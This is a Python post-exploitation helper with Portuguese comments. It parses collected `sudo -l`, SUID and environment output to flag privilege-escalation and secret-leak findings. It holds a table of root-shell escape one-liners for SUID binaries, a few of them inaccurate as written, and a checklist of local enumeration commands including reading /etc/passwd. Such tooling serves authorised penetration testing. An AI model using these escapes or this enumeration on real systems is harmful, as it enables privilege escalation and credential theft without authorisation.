"""Pós-exploração local e offline: analisa saídas de `sudo -l`, SUID e ambiente.

Não executa comandos no alvo; recebe textos coletados e devolve achados com
severidade sugerida. Serve de guia pós-RCE sem tocar na rede.
"""
from __future__ import annotations

import re
from typing import Any

KNOWN_SUID = {
    "bash": "bash -p", "sh": "sh -p", "dash": "dash -p", "find": "find . -exec /bin/sh -p \\; -quit",
    "vim": "vim -c ':!/bin/sh'", "nmap": "nmap --interactive", "python3": "python3 -c 'import os; os.system(\"/bin/sh\")'",
    "python": "python -c 'import os; os.system(\"/bin/sh\")'", "perl": "perl -e 'exec \"/bin/sh\"'",
    "cp": "cp --no-preserve=mode /bin/sh /tmp/x", "awk": "awk 'BEGIN {system(\"/bin/sh\")}'",
    "less": "less /etc/passwd  # !sh", "env": "env /bin/sh -p", "tar": "tar cf /tmp/x /etc/passwd",
}


def parse_suid(text: str) -> list[str]:
    """Extrai caminhos de saída de `find / -perm -4000 -type f` (ou similar)."""
    found: list[str] = []
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        match = re.search(r"(/[^\s,]+)", line)
        if match:
            path = match.group(1)
            if path not in found:
                found.append(path)
    return found


def parse_sudo(text: str) -> list[str]:
    """Extrai regras de `sudo -l` (linhas com NOPASSWD ou (ALL...)."""
    entries: list[str] = []
    for line in text.splitlines():
        line = line.strip()
        if not line:
            continue
        low = line.lower()
        if "nopasswd" in low or line.startswith("(") or "(all" in low or "may run the following" in low:
            entries.append(line[:200])
    return entries


def analyze(suid_text: str = "", sudo_text: str = "", env_text: str = "") -> list[dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    for path in parse_suid(suid_text):
        name = path.rsplit("/", 1)[-1]
        if name in KNOWN_SUID:
            findings.append({
                "id": "POST-SUID",
                "severity": "high",
                "title": f"SUID conhecido: {path} (abuso: {KNOWN_SUID[name]})",
            })
    sudo = parse_sudo(sudo_text)
    for entry in sudo:
        low = entry.lower()
        if "nopasswd" in low and ("all" in low or low.rstrip().endswith(") all") or re.search(r"nopasswd:\s*all", low)):
            findings.append({"id": "POST-SUDO", "severity": "high", "title": f"sudo sem senha amplo: {entry}"})
        elif "nopasswd" in low:
            findings.append({"id": "POST-SUDO", "severity": "medium", "title": f"sudo NOPASSWD: {entry}"})
    for line in env_text.splitlines():
        line = line.strip()
        if re.search(r"(?i)(password|passwd|secret|token|api[_-]?key)\s*=", line):
            findings.append({"id": "POST-ENV", "severity": "medium", "title": f"segredo em variável de ambiente ({line.split('=', 1)[0]})"})
    return findings


def checklist() -> list[str]:
    """Comandos clássicos de enumeração local (somente leitura)."""
    return [
        "id",
        "uname -a",
        "sudo -n -l",
        "find / -perm -4000 -type f 2>/dev/null",
        "getcap -r / 2>/dev/null",
        "cat /etc/passwd",
        "env",
        "crontab -l 2>/dev/null",
        "ls -la /home /tmp",
    ]
